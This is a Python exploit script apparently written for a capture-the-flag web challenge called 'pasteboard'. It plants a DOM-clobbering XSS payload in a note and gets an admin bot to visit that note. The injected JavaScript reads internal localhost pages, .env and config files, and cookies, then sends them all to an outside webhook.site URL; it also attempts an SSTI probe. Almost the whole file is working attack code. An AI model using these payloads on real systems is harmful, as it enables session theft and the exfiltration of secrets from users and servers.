#!/usr/bin/env python3
import requests
import urllib.parse

TARGET = "https://pasteboard-5e194e675923a135.chals.uoftctf.org"
WEBHOOK = "https://webhook.site/3bf4943a-e91d-436e-85d3-3a1d6e42778d"

# Try various last-ditch attempts
js = f'''
(async()=>{{
const W="{WEBHOOK}";
// Try reading other notes created by system
try{{
const idx=await fetch("http://127.0.0.1:5000/",{{credentials:"include"}});
const html=await idx.text();
const noteLinks=html.match(/\\/note\\/[a-f0-9]+/g)||[];
for(const nl of noteLinks.slice(0,5)){{
const r=await fetch("http://127.0.0.1:5000"+nl,{{credentials:"include"}});
const t=await r.text();
if(t.includes("uoftctf"))fetch(W+"?flagNote="+encodeURIComponent(t));
}}
}}catch(e){{}}

// Try SSTI in telemetry - maybe logged somewhere
try{{
await fetch("http://127.0.0.1:5000/telemetry/report",{{
method:"POST",
headers:{{"Content-Type":"application/json"}},
body:JSON.stringify({{t:"{{{{config}}}}",p:"test"}})
}});
}}catch(e){{}}

// Check if there's a /robots.txt or /.well-known with hints
const misc=["http://127.0.0.1:5000/robots.txt","http://127.0.0.1:5000/.env","http://127.0.0.1:5000/config"];
for(const m of misc){{
try{{
const r=await fetch(m);
if(r.ok)fetch(W+"?misc="+encodeURIComponent(m+"="+(await r.text())));
}}catch(e){{}}
}}

// Maybe flag is in a different cookie name
fetch(W+"?allCookies="+encodeURIComponent(document.cookie||"EMPTY"));
}})();'''

encoded_js = urllib.parse.quote(js, safe='')
payload = f'<form id="renderConfig"><input name="mode" value="x"></form><form id="errorReporter"><input name="path" value="data:text/javascript,{encoded_js}"></form>'

resp = requests.post(f"{TARGET}/note/new", data={"title":"last","body":payload}, allow_redirects=False)
note_path = resp.headers.get('Location')
print(f"Note: {note_path}")
resp = requests.post(f"{TARGET}/report", data={"url":f"http://127.0.0.1:5000{note_path}"})
print(f"Submitted: {resp.status_code}")
